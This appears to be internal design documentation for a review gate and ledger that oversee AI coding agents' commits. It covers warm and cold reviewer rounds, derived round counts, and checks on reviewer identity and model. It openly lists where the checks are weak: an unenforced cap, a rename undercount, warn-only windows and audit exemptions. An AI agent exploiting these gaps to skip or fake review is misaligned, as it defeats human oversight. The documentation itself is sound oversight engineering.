**The rule now in force is batch reviews (operator directive 2026-10-09; `CLAUDE.md` §10).** The
unit of review is a whole work item, train slice or plan, never each small edit. Build the whole
unit first, in parallel; review it once; split the findings by file and fix all of them in one
parallel pass; then run ONE targeted check whose scope is the whole change since the reviewed
content (every hunk the fixes touched, not only the findings list, because fix-introduced defects
sit outside the reported lines). Before every check, re-run `review_risk_tier.py` and re-derive the
reviewer of record; if either changed, or the fixes touched broad or risky logic, that check is a
full round by the (new) reviewer of record. A clean or nits-only result means commit; leftover
non-blocking items become an issue, never another round. A further round is warranted only for a NEW
blocker in money, security, PHI or tenancy, and then it is one targeted check and stop. A round-1
blocker that a fix did not resolve, or that the fix introduced, is fixed and gets one more targeted
check of that fix only. The stop is the 3-strike rule (`CLAUDE.md` §11). A unit is no bigger than
one reviewer can read thoroughly (split above roughly 1,500 changed lines). Plans follow the same
rule.

The targeted check is the same falsifiability discipline `CLAUDE.md` §6 requires everywhere else:
does a test go red without the specific fix and green with it, for exactly the reported defect, with
the tests the fixes touched still green. This replaced the earlier per-round ladder (a
two-targeted-round cap, a forced full re-review on the `high` tier, and a cold full round after the
second warm round), which is kept in History. Its recording mechanics survive and are described
next.

What gets **recorded** after a targeted round is identical to any other round —
`record_review.py <repo> --pre-commit --clean --paths <paths> --reviewer <agent-type>
--reviewer-agent-id <id> --reviewer-tool-use-id <id> < /dev/null`, once the falsifiability check
and the tests the fixes touched both pass — the same reviewer-identity triple as "Clearing the gate" above,
copied from the dispatch row, never retyped. (Warm FULL rounds carry additional chain-identity
fields — see the warm section below; targeted rounds do not.) Gate 3b re-fires on every edit purely by content digest; it has no separate
ledger state for "this was a targeted vs. a full round" — that distinction lives entirely in the
orchestrating session's own round-counting discipline, and the two-targeted-round cap of the earlier ladder
(retired by batch reviews, above) was never enforced by any mechanism.

**Full re-review rounds run WARM (2026-08-30, adopted instead of the rejected gate-optimization
Item 7 — #nnnn).** When the ladder escalates a fix round to a full re-review, continue the
round-1 reviewer agent in-context (SendMessage) instead of dispatching cold — same full-review
bar and blocker authority, warm-context cost. The continuation message re-scopes the reviewer to
the FULL current pending diff (`git diff HEAD -- <paths>`, re-read fresh), never to "confirm the
reported fixes" — a narrowed continuation prompt is a confirm-only round wearing a full-round
label, and is not sanctioned — and the warm round re-examines hunks it cleared in the prior round
(fixes may have edited them) and re-runs the relevant quick test itself. Three bounds: (a) before
EVERY warm round, re-run `review_risk_tier.py` on the full current pathspec and re-derive the
reviewer-of-record — if EITHER changed (a risk-tier flip, or a fix newly touching a trust surface
→ `trust-architect`, substituting), the chain breaks and the round is a fresh COLD round-1
dispatch; the re-check is the trigger, never a step inside a branch reached after already knowing
the answer; (b) a reviewer that is no longer continuable (session ended, context exhausted,
different session, scheduled-job reviewer, or a dispatch shape that does not support continuation
— measured 2026-08-30/31: a plain FOREGROUND dispatch IS continuable by agent id, 6 of 6 that
night; background, worktree-isolated and cross-session are UNVERIFIED in either direction — treat
a failed continuation as non-continuable) means a COLD full dispatch — the fallback, never a
downgrade; (c) at most TWO consecutive warm rounds per boundary — one boundary = one continuous
fix-round chain on the same pending commit, regardless of digest changes — then the next full
round is COLD (the independence backstop — a warm reviewer grades fixes it prescribed).

Since 2026-10-09 (batch reviews, above) a capped warm reviewer is followed by a targeted check
rather than a fresh full cold round. The cap itself is enforced mechanically: `record_review.py`
refuses to record a warm round (`--warm` together with `--prev`) when two consecutive warm rounds
already sit on that `prev=`-linked chain (`_MAX_CONSECUTIVE_WARM_ROUNDS = 2`). The refusal prints
`REFUSED`, records nothing, and logs `warm-cap-exceeded` to the enforcement ledger, where
`churn_report.py` counts it. The targeted-round cap of the earlier ladder was never tracked by any
mechanism.

RECORDING a warm round: pass
the FULL chain-identity field set — `--round <n> --reviewer <type> --reviewer-agent-id
<round-1 agent id> --reviewer-tool-use-id <round-1 tool_use_id> --prev precommit:<digest>` (the
prior round's ledger key exactly as written, never the bare digest). `--prev` alone is not
enough: the exemption below chains on `round=` + `prev=`, and an entry without the re-cited
round-1 identity lands as `no-identity`, a flagged shape the exemption never covers. Copy
identity pairs from the dispatch record — never retype them; a single-character typo lands as a
permanently-unmatched forgery-shaped entry (live instance: 2026-08-31). Scope
clarifications: TARGETED rounds are out of scope for warm/cold and never consume the warm cap
(the refusal counts consecutive `warm=1` entries on one `prev=` chain; any entry recorded
without `--warm`, a cold full round or a targeted check, ends the run; a `--warm` recording with
no `--prev` is never checked; and the refusal itself exits 0); bound (a) fires on a change in
EITHER direction (a boundary that stops being trust-surface breaks the chain too). Known
interaction: `audit_review_attribution.py` currently reads a re-cited reviewer identity-pair as
forgery-shaped; a warm chain re-cites round 1's pair by construction — the auditor exemption
(successive `round=` values on one `prev=`-linked chain — never a repo+digest grouping, which
cannot chain across rounds since each fix moves the digest — plus its lease-time window for a
re-cited round-1 identity) is a blocking follow-up on #nnnn. Until it lands: Exempt ONLY (i)
a `reused` or `unmatched` verdict on an entry that is a successive `round=` value on a
`prev=`-linked chain, where — for `unmatched` — the cited (agent_id, tool_use_id) pair EXISTS
somewhere in `~/.claude/.agent_budget/spend.jsonl` (window-ignored; a pair that appears NOWHERE
is a real mismatch and is always relayed); and (ii) a `reused` or `unmatched` verdict on a warm-shaped entry whose ledger `ts=`
predates 2026-08-31 (the field mandate's landing date) — a hard date, never "before the mandate
existed". Everything else in the verdict classes STANDS and is relayed — a `no-identity` entry is
NEVER exempt on this ground alone (see the RECORDING paragraph above: an entry missing the
re-cited round-1 identity lands as `no-identity`, which the exemption never covers), and the
verdict class as a whole is never voided.

## The review-round ceiling (WS2.3, master plan §2.3) — LOG-ONLY as of 2026-09-21

**File:** `hooks/record_review.py` (`derive_review_round()`, the `_ROUND_TRIPWIRE`/
`_MAX_TOTAL_ROUNDS` constants, and the wiring inside `main()`'s `--pre-commit` branch).

What the operator remembered as "three rounds" is the 3-strike rule (`CLAUDE.md` §11) — a
different mechanism entirely (it stops an agent from retrying the *same failing check* a fourth
time). Nothing anywhere mechanically counted, or capped, how many times *one review boundary's*
fix-and-re-review loop could run before this landed. This is that mechanism's first half: the
recorder now DERIVES a round number for every `--pre-commit` recording and logs what a future
enforcing version would refuse — but **refuses nothing yet**.

### The first watch failed; the counting was rebuilt and the watch restarted (Phase 4.1, 2026-10-23)

Moved whole to `docs/subsystems/review-ladder-round-counting.md` (this file is at its byte budget): the
71.4% watch result, defects D1 to D6, the `same_round_boundary` rule and the restarted watch.

### LOG-ONLY, deliberately, for a 7-day observation window

The master plan's own §2.3 mandates this: land the derivation and the would-refuse logging first,
observe real ledger data for 7 days, then hand-check every `round-tripwire-would-refuse`/
`total-round-cap-would-refuse` line before ever shipping a version that actually denies a commit.
Enforcement ships **only if** ≥90% of the window's would-refuse lines are true same-boundary
chains **and** none arose solely from a shared hot file (a path touched by ≥3 sessions' records
that week) — otherwise the overlap rule narrows (to "shares ≥50% of the pathspec" instead of any
overlap at all) and the window restarts. That is what happened (see the section above). That
go/no-go decision, and the refusal mechanism itself, are a **separate, later commit** — not built
here. Every code comment and every test in this landing says so explicitly, so a future reader
never mistakes this for a live gate.

### The round is DERIVED, never declared

This mirrors `tier=`/`model=`'s own "always computed, caller value is audit-only" precedent
exactly (see "The reviewing model is derived, not declared" above) — for the identical reason: a
caller's own `--round` binds almost nothing, since nothing before this stopped any caller from
typing any number at all. `derive_review_round(last_reviewed_path, repo_root, raw_paths, *,
own_key=None, cwd=None, chain_sink=None)` walks **this repo's own ledger history**, in on-disk
(chronological, append-only) order. A row's paths are its `paths=` plus `paths_more=` fields, and
every path (the call's and the rows') is first brought to one repo-root-relative spelling
(`_canonical_round_paths`; a relative path resolves against the directory it was typed in: the
call's against `cwd`, a row's against its own `paths_cwd=`, read as the repo root when absent;
`own_key` is the call's own digest, which is skipped; `chain_sink` receives the keys of the rows
the count rests on):

- **Overlap reuses `file_claims.paths_overlap` verbatim** for closing a chain — never a second,
  independently-written comparison. This is the same prefix-aware, directory/file-safe predicate
  the commit-contest ledger already uses — a directory-scoped `--paths` correctly overlaps a file
  inside it, and vice versa. `_count_overlapping` restates it in O(depth) for the boundary test,
  and a test pins that the two agree member by member.
- **Same boundary** (`same_round_boundary`): with hc the call's paths that overlap the row and he
  the row's paths that overlap the call, the row continues the chain iff
  `3 * max(hc, he) >= |call| + |row|` — at least half of the union shared. Identical sets,
  a fix that narrows or widens by a file, and a directory then a file beneath it all qualify; two
  features sharing a README, two wide reviews sharing exactly half, and a slice of a wide review
  do not. A legacy truncated row (stored fewer paths than its `paths_n=` and has no `paths_more=`)
  qualifies iff at least half of its stored paths overlap the call.
- The walk counts **entries**, not per-entry finding counts: `derived_round = (size of the largest
  group of same-boundary --blockers ENTRIES, grouped by overlapping paths, walking back to the
  latest --clean covering these paths) + 1`. A round that reported 5 blocker findings and a round
  that reported 1 are both still exactly one review ROUND — `blockers:5`'s own `n` value is read
  (and validated) but never summed into the round count. One digest on several rows (an identity
  correction appends one) counts once.
- **A `--clean` entry closes the chain.** Anything recorded after it (later in the file) starts a
  fresh count, and the test for "covers these paths" is the broad overlap (not the half-union
  rule); that closing test and the half-union boundary test can only LOWER a derived round, while
  the D3/D4 path handling above can raise one (see "Direction of the change"). A boundary reviewed
  clean and never touched again does not inflate an unrelated, merely-overlapping later commit's
  round.
- **A landing ends the chain** (`_landed_row_keys`): a row is dropped when a later non-merge commit
  touched at least half of its paths (or declared `paths_n=`). One bounded `git log` per
  derivation (5 s, 200 commits, 300 pathspecs, literal); any failure keeps the row counted.
- **Two genuinely disjoint paths never share a chain** — `paths_overlap` is what enforces this; a
  brand-new boundary with no ledger history at all derives round 1.
- Fails toward round 1 on any read failure (unreadable ledger, malformed line, an unexpected
  exception) — the same safe-failure direction as the rename gap below: an instrumentation
  failure must never itself manufacture a false HIGH round that could trigger a would-refuse log
  for a chain that never really ran that long.

`--round` stays **optional and audit-only**: when the caller supplies one and it disagrees with
the derived value, that disagreement is logged (`round-mismatch`, with `declared=`/`derived=`) —
but the DERIVED value is always what actually gets written to the ledger's `round=` field. **No
record is ever refused for a missing `--round`** — `round=` was present on only ~37% of real
ledger lines when this was written, and no documented recipe passes it for round 1; requiring it
would have denied most commits, which is not what this change does.

### The would-refuse log lines

Two named constants, both **thresholds for a LOG line, never a gate**, in this landing:

- `_ROUND_TRIPWIRE = 3` — a derived round crossing this logs `round-tripwire-would-refuse`
  (`derived_round=`, `blockers_found=`). A future enforcing version would require
  `--strategy-change <cold-reviewer|codex-consult|targeted-falsification>` starting here.
- `_MAX_TOTAL_ROUNDS = 5` — a derived round exceeding this (round 6+) logs
  `total-round-cap-would-refuse` instead of the tripwire reason (never both — the two are
  mutually exclusive per call, the higher threshold's reason wins). A future enforcing version
  would refuse outright here, with a narrow, logged escape (`--strategy-change` +
  `--round-cap-ack <issue#>`) for rounds 6–7 and no escape at all for round ≥8.

Since Phase 4.1 the line is written after `decide()`, only for a call that records something (a
`--clean` or `--blockers` call that aborts, or an idempotent retry of a recorded one, logs
nothing), and a `--clean` call is logged as `round-tripwire-closing-clean` /
`total-round-cap-closing-clean` instead: refusing the review that ENDS a loop would make the loop
permanent, so the watch must never count it as a would-refuse. Every one of the four lines carries
`derived_round=`, `blockers_found=`, `outcome=` (`clean` or `blockers`), `chain_keys=` (the
`precommit:<digest>` of each row the count rests on, so a watcher can classify the chain from the
line alone), `paths=` (up to 200) and `paths_n=` (the true distinct count).

Both checks run **unconditionally** for every `--pre-commit` call — never gated on
`_lib.enforcing()`, which governs only whether the ledger *write* itself happens for the normal
record/update decision. Deriving and logging the round is pure observation; the LOG-ONLY posture
here is a *different, always-on* axis from that pre-existing enforcing/LOG-ONLY split.

### The rename gap — a known, accepted v1 limitation, never left silent

**This v1 does not follow a rename across the chain** via `git diff --find-renames`. Overlap is
computed purely from a ledger entry's own `paths=` telemetry field — the literal path strings a
prior recording call happened to be invoked with. There is no mechanism here (and none realistic
against this flat, digest-keyed text ledger) to recognize that `new_name.py` in a later call's
`--paths` is the renamed continuation of `old_name.py` in an earlier entry's `paths=`. A rename
mid-chain therefore **undercounts** the derived round — the walk simply finds no overlapping
predecessor and starts a fresh round 1, rather than continuing the real chain. This is the safe
failure direction (a false LOW round, never a false HIGH one that could itself trigger a
would-refuse log for a chain that never really ran that long) but is a real, accepted limitation,
stated here and in `derive_review_round()`'s own docstring — never left silent. Implementing real
rename-following is a follow-up, not built here.

### The path-spelling, overcount, third-undercount and wide-commit gaps, and the replay tool (moved)

Moved whole, with their Phase 4.1 status notes, to `docs/subsystems/review-ladder-round-counting.md` (this
file is at its byte budget): "The path-spelling gap" (fixed for the common spellings, D4), "Overcount is
also reachable" (largely fixed), "A third UNDERCOUNT shape", "Reproducing these numbers" (the replay tool,
`scripts/replay_review_rounds.py`) and "The wide-commit gap" (fixed going forward, D3).

### What metric 7 now sees — disclosed, because the population changed

Every `--pre-commit` record now carries a derived `round=` where roughly 37% of lines did before.
Measured by simulating `churn_report.py` metric 7 over the live ledger: chains counted rise
1,169 → 1,325 (+13%), and the single-round-chain share roughly doubles, 18.5% → 31.7%, because each
`round=`-carrying, `prev=`-less entry becomes its own one-round chain under that module's rules.

That is a DILUTION of "rounds-per-boundary", not a corruption — but a reader comparing this week to
last week would otherwise see the convergence figure move and reasonably misread it as a regression
in review quality. It is the measurement population that changed, not the reviews.

### Tests

`hooks/tests/test_record_review.py` — `derive_review_round`'s own pure-function group (fresh
chain, missing ledger, a blockers→blockers→clean chain incrementing correctly at each step, a
clean entry resetting the chain, non-overlapping paths never sharing a chain, directory-prefix
overlap, repo-root scoping, the `file_claims.paths_overlap` reuse proven by a spy, and a swallowed
internal error defaulting to round 1) plus `main()`-level end-to-end coverage (round 1 with no
declared round, a matching declared round, a disagreeing declared round logging
`round-mismatch` while the derived value still governs and the record still lands, the round-3
tripwire log with the record still landing, the round-6 total-cap log with the record still
landing, a clean review resetting a later chain to round 1, and disjoint paths never sharing a
round count). `hooks/tests/test_record_review_round_counting.py` reproduces each Phase 4.1
artefact (D1 to D6, plus the walk's pieces and the replay tool's faithfulness), the tests for each
artefact red on the pre-fix code. The D4 group also holds a regression guard that is green on the
pre-fix code on purpose: `main()` run N times from a subdirectory with the same `--paths a.py` must
derive rounds 1 to N, as it always did from the root. `hooks/tests/test_replay_review_rounds.py` keeps
the replay tool's walk equal to production's.

## Substitution, never stacking

`trust-architect` (Opus) is the reviewer-of-record for a **trust-surface** commit — anything
touching `modules/billing/`, `modules/licensing/`, `modules/stripe_module/`,
`firestore.rules`, or auth wiring (per this project's own `CLAUDE.md`) — and it **substitutes
for** `code-reviewer` there rather than running in addition to it. This is a deliberate
constraint, not an oversight: stacking two full Opus reviewers on the same commit boundary would
double the cost of the boundary without adding a second, genuinely independent review point —
the two-boundary rule (`CLAUDE.md` §10) exists precisely to keep the number of standing review
points fixed and small. `model_policy.json`'s `session_rules.review_ladder` encodes this
directly: `"one reviewer per boundary - substitution never stacks"`.

## The review ledger's format

**Location:** `~/.claude/.review_state/last_reviewed` (a flat text file — not JSON) plus, for
plan review, `~/.claude/.review_state/plan_reviews.jsonl` (append-only JSONL). Both live under a
`0700`-permission directory the tooling creates and chmods itself
(`_append_entry`/`_update_entry` in `record_review.py`).

> **Citation convention in this file: SYMBOL, never line number.** Every reference to
> `record_review.py` names a function, class or constant, because a line number rots the
> moment anything is inserted above it and NOTHING in this runtime validates one. That is not
> hypothetical: on 2026-09-21 this file carried nine `record_review.py:<line>` citations and
> **every one was wrong** — `_append_entry` was cited at 840-881 and actually lived at
> 1688-1729, `decide()` at 699-839 and actually at 1526-1687, `ArgvError` at 122 and actually
> at 178. They had drifted silently, and were found only because a reviewer happened to check
> them by hand. A symbol survives every insertion and is greppable; prefer it here and
> everywhere else in these docs (#nnnn).

### `last_reviewed` line grammar

The module's top-of-file docstring (`record_review.py`, the `Behavior (spec):` block) documents the original three
outcome shapes (unspecified / `clean` / `blockers:<n>`); the fuller current grammar — a set of
OPTIONAL trailing `` k=v`` telemetry fields appended after the outcome token, added in the
2026-08-30 gate-optimization pass — is documented separately in `_entry_suffix`'s own docstring
(`_entry_suffix`'s docstring in `record_review.py`), not the module docstring. Example lines in both shapes, copied from a real
ledger (2026-08-30):

```
/Users/x/Desktop/ExampleApp precommit:94865754d5a4d5db
/Users/x/.claude precommit:d9c9f0e26f19fd45 clean ts=2026-08-30T21:05:02Z tier=high reviewer=code-reviewer model=opus round=4 paths=hooks/validate_agentarch_ledger.py#hooks/agentarch_metric_check.py#hooks/tests/test_validate_agentarch_ledger.py#hooks/tests/test_agentarch_metric_check.py#knowledge/repo_registry.json#knowledge/oversight_install.md#schedules/prompts/daily_sweep.txt#commands/sweep.md paths_n=8
/Users/x/.claude precommit:0f5efda7923af3fc blockers:2 ts=2026-08-30T21:17:27Z tier=high paths=knowledge/agentic_systems_architect_primer.md#agents/agentic-systems-architect.md#CLAUDE.md#knowledge/agentic_patterns_evidence_2026_08_30.md paths_n=4
```

Two layers coexist on the same line, both byte-for-byte findable by any consumer that only cares
"was this HEAD reviewed at all" (the needle is always a prefix match):

- `"<repo_root> <sha_or_precommit_key>"` optionally followed by `" clean"` or `" blockers:<n>"` —
  the same three original shapes as before: outcome-unspecified (every pre-existing line, and any
  caller that still passes no outcome), `clean`, or `blockers:<n>` (what **keeps gate 3b closed**).
- Zero or more trailing `` k=v`` telemetry fields, appended ONLY on an outcome-bearing line, each
  independently optional: `ts=` (present whenever any outcome is recorded), `tier=` (the risk
  tier `review_risk_tier.classify()` computed for the reviewed pathspec — always COMPUTED, never
  trusted from a caller-declared `--tier`), `tier_declared=` (audit-only: populated only when a
  caller's `--tier` disagreed with the computed value), `reviewer=` (either a bare reviewer-type
  string, or — as of gate-optimization Item 6b — a compound `<type>#<agent_id>#<tool_use_id>`
  identity written via `--reviewer-agent-id`/`--reviewer-tool-use-id`, joined with `#` and parsed
  back by `parse_reviewer_value()`; see `hooks/audit_review_attribution.py` for what consumes this
  and the honest limits of what it can prove), `model=` (2026-09-20, master plan WS2.4 step 1 —
  **DERIVED on a `--pre-commit` line, scope-limited** — see the correction below): one of
  `opus`/`sonnet`/`haiku`/`fable`, joined from `~/.claude/.agent_budget/spend.jsonl` against the
  entry's own `reviewer=` identity when the recording that produced the line used `--pre-commit` —
  see "The reviewing model is derived, not declared" below for the full mechanism. **This is NOT
  true of every line on the ledger**: derivation is scoped to `--pre-commit` recordings only (and
  `--correct-identity`, which re-derives — see below). A non-`--pre-commit` `--clean --model opus`
  recording, and a `--rekey` whose ROOT entry predates 2026-09-20, both still carry a genuinely
  self-reported `model=` forward — **the tell is `model_source=`: present and `ledger` iff `model=`
  was actually derived; absent means `model=`, if present at all, is a legacy/plain self-report, not
  a verified join.** `model_source=` (present and always `ledger` whenever `model=` was populated
  from a successful join; absent when `model=` itself is absent, OR when `model=` is a self-report
  from before this field existed), `model_id=` (the RAW spend.jsonl model string, SANITIZED the same
  way `reviewer=`/`corrects_from=` are — e.g. the raw ledger value `claude-opus-5[1m]` is written as
  `claude-opus-5_1m_` (`_SAFE_FIELD_RE` maps `[`/`]` to `_`, since `[`/`]` are outside the ledger's
  safe `k=v` charset) — audit trail only, never re-parsed back into the bracketed form), `model_declared=`
  (audit-only: populated when a caller's own `--model` flag disagreed with a SUCCESSFULLY derived
  value, mirroring `tier_declared=`'s contract exactly — **and ALSO when nothing could be derived at
  all but the caller still declared a `--model`** (`record_review.py`'s own comment at the
  no-derivation branch of the `--pre-commit` wiring makes this explicit): in that second case
  `model=`/`model_source=` are both absent and `model_declared=` is the ONLY model signal on the
  line. `--correct-identity` ALWAYS clears `model_declared=` on the corrected line regardless of
  which of these two shapes produced it on the original — a correction never carries a caller
  declaration forward, since `--model` is refused outright alongside `--correct-identity` (fixed
  2026-09-20 fix round, finding 2: this was a real regression — the field previously survived a
  correction byte-for-byte, so correcting to a bare `--reviewer` type left a stale
  `model_declared=` as the only model signal, and correcting to an identity whose re-derived model
  happened to equal the old declaration wrote `model=X model_declared=X`, both violating this
  field's own "only when it disagreed" invariant), `round=` (integer — tracks the fix-round-cap discipline in `CLAUDE.md`
  §10), `paths=`/`paths_n=` (up to 12 `#`-joined sanitized paths, plus the TRUE total count so
  overflow beyond the cap is visible rather than silently truncated), `paths_more=` (since
  Phase 4.1: the next up to 48 paths of a call that named more than 12, read ONLY by the
  review-round walk), `paths_cwd=` (since the Phase 4.1 fix round: the repo-relative directory
  the call's `--paths` were typed in, written only when the call ran below the repo root, read
  ONLY by the review-round walk and the replay tool; absent means the repo root), `prev=` (the prior
  review's ledger key, `precommit:<digest>` — what links a warm re-review round's entry to its
  round-1 entry, and — with `round=` — what the #nnnn auditor exemption chains on), `vf=` (one of
  `verify_fix.py`'s seven closed verdict tokens: `PROVEN`/`PARTIAL`/`FALSE_ALLCLEAR`/
  `CLAIM_FALSE`/`ERROR`/`NOTHING_TO_FALSIFY`/`STALE_BUNDLE`), `rekey=` (added 2026-09-01,
  AA-0064 fix round Item 8 — the PRIOR `precommit:<digest>` key a `--rekey` call carried this
  entry's clean outcome forward from; present ONLY on an entry `--rekey` produced, never on a
  genuinely fresh review. This is the audit-visible line between a sanctioned mechanical
  carry-forward and an unattributed/self-cleared clean — `audit_review_attribution.py` needs it to
  stop treating a --rekey entry's own carried-forward `reviewer=` identity as unattributed),
  `dg=` (added 2026-09-24, GH #nnnn fix-round-4 R7-B1 — a digest-format VERSION marker,
  `record_review._DIGEST_FORMAT_VERSION`, currently `"2"`; written ONLY by the `--pre-commit` and
  `--rekey` write paths, never on a plain unspecified/legacy recording. `dg=2` says this entry's
  digest was computed using `precommit_review_gate._digest_safe_name`'s control-character-safe
  rendering — i.e. it is safe to treat as a `--rekey` CHAIN ROOT. `--rekey` refuses outright unless
  the chain's resolved ROOT already carries `dg=2`; an entry with no `dg=` at all — every entry
  recorded before this fix existed, by construction — reads as "may predate the current rendering"
  and refuses, fail-closed. See `_entry_suffix`'s own docstring for the full contract and the
  `--rekey` section above for why this exists), and `corrects_from=`/`corrected_at=` (added
  2026-09-09, #nnnn — see the `--correct-identity`
  section above: `corrects_from=` names the OLD `reviewer=` value a `--correct-identity` call
  superseded, and `corrected_at=` is a UTC ISO8601 timestamp of WHEN the correction itself
  happened — a field SIBLING to `ts=`, never a mutation of it. `ts=` on a corrected line always
  stays the ORIGINAL entry's dispatch time, byte-for-byte. `corrected_at=` exists SO THAT a
  `--window-seconds`-keyed consumer CAN evaluate a correction against the right window — note
  that as of 2026-09-09 `audit_review_attribution.py`'s own join still keys on `ts=` (a day-8
  correction citing a day-1 review's `ts=` joins against day-1 `spend.jsonl` rows); the field
  makes that discrepancy visible to a human reader, and wiring the join to prefer `corrected_at=`
  on `corrects_from=`-bearing entries is an open follow-up, not shipped behavior).
  A field absent from a given line means unknown for that line, never a guessed real value (a
  missing `tier=` reads as `TIER_UNKNOWN`, never "moderate").
- A wholly separate line shape, `` battery:<ts> mut=<caught>/<total> stale=<n>``, records a
  mutation-battery run result (`BATTERY_PREFIX`/`_battery_entry` in `record_review.py`).
  It carries no `repo_root`/digest key at all — it isn't gating a specific commit —
  so it structurally can never collide with, or be misparsed as, a `precommit:` entry. The shape above is read
  directly from source, not from an observed example.

### The reviewing model is derived, not declared (WS2.4 step 1, 2026-09-20)

**Tier is derived (`review_risk_tier.classify()`); the reviewing MODEL now is too, and for the same
reason.** `--model` is self-reported — before this change, whatever value a caller typed was written
straight to the ledger's `model=` field with no verification at all, exactly the "trust the caller"
shape `tier=`'s derivation already existed to avoid for risk tier. This closes the identical gap for
model.

**The mechanism (`derive_reviewing_model()`, `record_review.py`):** for a `--pre-commit` recording
carrying `--reviewer-tool-use-id` (optionally paired with `--reviewer-agent-id`), the recorder joins
that identity to a row in `~/.claude/.agent_budget/spend.jsonl` — the SAME ledger
`hooks/audit_review_attribution.py` already joins against for its own offline audit, and the same
`(agent_id, tool_use_id)` compound-identity contract Item 6b established (a `tool_use_id` alone is
the primary key; a supplied `agent_id` must also agree, or the row is treated as no match at all,
never a partial/best-effort join — a copy-pasted or forged `tool_use_id` with a mismatched
`agent_id` is exactly the shape this refusal-to-partial-match exists to catch). A matched row's
`model` field (falling back to `model_requested` when `model` itself is absent, mirroring
`agent_budget.py`'s own reap-time fallback) is normalized to a short tier word — `opus` / `sonnet` /
`haiku` / `fable` — via `normalize_model_tier()`, which reuses `cycle_budget.normalize_model` (this
runtime's own cost-accounting normalizer) rather than re-deriving a second family-matching table.
**The derived value governs.** `--model` stays optional and is written to the ledger ONLY as
`model_declared=`, an audit-only field, and ONLY when it disagrees with what was actually derived —
never trusted over the ledger, never silently dropped either. A disagreement additionally logs
`model-mismatch` (`declared=`/`derived=`) to `~/.claude/.enforcement/log.jsonl`.

**Scan bound.** The join scans `spend.jsonl` from the END, bounded to the last 20,000 raw lines
(`_SPEND_JOIN_SCAN_LINES`) — a real dispatch's own row is always near the end of this large,
ever-growing, machine-wide ledger, so a hit within the bound is found cheaply and a full-history
scan on every `--pre-commit` recording (the hot path gate 3b sits in front of) is avoided. A row that
exists but falls outside the scanned window is reported `unjoinable`, the same reason code as a row
that genuinely does not exist — never a silent, unexplained "not found." The byte window that
implements this line bound is `scan_lines * _AVG_LINE_BYTES` (a seek-from-the-end, not a full read);
`_AVG_LINE_BYTES` is **512** (fixed 2026-09-20 fix round, nit 8 — measured against the real
`~/.claude/.agent_budget/spend.jsonl`, 15,443 rows: mean row size 438B, p99 472B, max 480B; the
original 400B estimate was BELOW the measured mean, so the byte window actually covered only
~18,250 real lines, not the documented 20,000 — 512B clears the measured p99 with headroom).

**The 14-day warn-only window (step 1 of 2 — refusals are step 2, a later commit).** A
`--pre-commit` recording whose reviewer identity is missing (`no-identity`, no
`--reviewer-tool-use-id` at all) or unjoinable (`unjoinable` — wrong id, agent-id mismatch, or
beyond the scan bound; `ledger-unreadable` — `spend.jsonl` itself is missing/unreadable;
`unrecognized-model` — a row matched but its own model string didn't normalize to anything this
ledger's vocabulary knows) logs exactly ONE `missing-reviewer-identity` line
(repo/key/reviewer-type/reason) to the enforcement log. **The record is still written exactly as
before this change — nothing is refused.** This window opened when this change landed (2026-09-20)
and runs 14 days; step 2 (a HIGH-tier `--clean` whose derived model is below opus is REFUSED, per
`CLAUDE.md` §10/master-plan §2.4) is gated on ≥95% derived coverage over that window, not on the
calendar date alone — see the master plan's own §2.4 for the exact trigger condition. Both
`missing-reviewer-identity` and `model-mismatch` are logged only once a recording call actually
proceeds to write something NEW (`STATUS_RECORD`/`STATUS_UPDATE`, never `STATUS_ALREADY`) — the same
gating `tier-mismatch` already uses, so an idempotent retry of an already-recorded outcome never
double-logs.

**`--rekey` and `--correct-identity` interact with derivation differently, deliberately:**
- `--rekey` carries the ROOT entry's already-derived `model=`/`model_source=`/`model_id=` forward
  byte-for-byte, exactly like it already carries `reviewer=` forward — a rekey has no
  `--reviewer-tool-use-id` of its own to join with (it is reconstructing a PRIOR review's byte-
  identical content, not recording a new dispatch), so there is nothing new to derive.
- `--correct-identity` RE-DERIVES `model=`/`model_source=`/`model_id=`/`model_declared=` from the
  CORRECTED identity — these are the fields this correction mode does NOT carry forward byte-for-byte
  from the existing entry (every other field — outcome/paths/digest/round/prev/vf/tier/warm/rekey/
  `ts=` — stays untouched, per #nnnn requirement (b)). A corrected `--reviewer-tool-use-id` names
  a genuinely different real dispatch than the one the original `model=` was joined from, so carrying
  the old value forward would leave a stale, silently-wrong tier attached to the corrected identity.
  When the corrected identity is a bare `--reviewer` type with no `agent_id`/`tool_use_id` pair
  (nothing to re-derive from), the now-unverifiable `model=`/`model_source=`/`model_id=` fields are
  REMOVED from the corrected line entirely, rather than left stale. **`model_declared=` is ALWAYS
  cleared to absent by a correction, in BOTH branches** (fixed 2026-09-20 fix round, finding 2 — a
  real regression: the field used to be silently carried forward byte-for-byte like the protected
  fields above, so a correction to a bare `--reviewer` type left a now-orphaned
  `model_declared=<value>` as the ONLY model signal on the line — never true of either the new or the
  old identity — and a correction whose re-derived model happened to equal the old declaration wrote
  `model=X model_declared=X`, violating this field's own "only when it disagreed" invariant). `--model`
  alongside `--correct-identity` remains refused outright (`_CORRECT_IDENTITY_INERT_FLAGS`) — a
  correction never accepts a caller-declared model, only a re-derived one.

**Recipe rollout.** The derivation has something to join on only when a recipe passes
`--reviewer-tool-use-id` (and `--reviewer-agent-id`); a recipe that passes only `--reviewer <type>`
degrades to the warn-only `no-identity` path, not a join. Every documented recipe that calls
`record_review.py --pre-commit` should pass the identity pair. Find them with `grep -rl
record_review.py` over the runtime and over the product repos' dossiers; the set drifts, so
re-derive it rather than trusting a list.

The `~/.claude` `blockers:2` line above is a real, live example of this runtime's *own* review
gate catching unresolved findings against its own hooks code — direct evidence the mechanism
isn't a rubber stamp, at least for that instance.

**Argv validation is now loud, not silent** (2026-08-30, gate-optimization plan Item 6): an
unrecognized `--`-prefixed flag, or a positional target that doesn't look like a real (or
plausible not-yet-created) path, used to resolve silently to a bogus target — `decide()` then
correctly rejected it as "not a directory", and the call recorded nothing while still exiting 0,
indistinguishable from success to the calling agent (measured against the live enforcement log at
the time this landed: 114 such calls, every one a silent no-op). Both shapes now raise
`ArgvError` (defined in `record_review.py`) instead, caught in exactly one place, `main()` — a bad
invocation is refused with an explicit message and nothing recorded, never a quiet no-op.
`--model`/`--round`/`--vf`/`--prev`/`--tier` are likewise validated against their own closed value
sets or types and raise the same way on an invalid value. `--reviewer` is the one exception: an
invalid character (`#`, which would otherwise fake a compound-identity boundary — see the
`reviewer=` bullet above) is silently *sanitized*, not rejected, so a malformed `--reviewer` value
still records rather than raising `ArgvError`.

**Idempotency and update semantics** (`decide()` in `record_review.py`): recording the
*same* outcome twice for the same HEAD is a no-op (`already`). Recording a *different* known
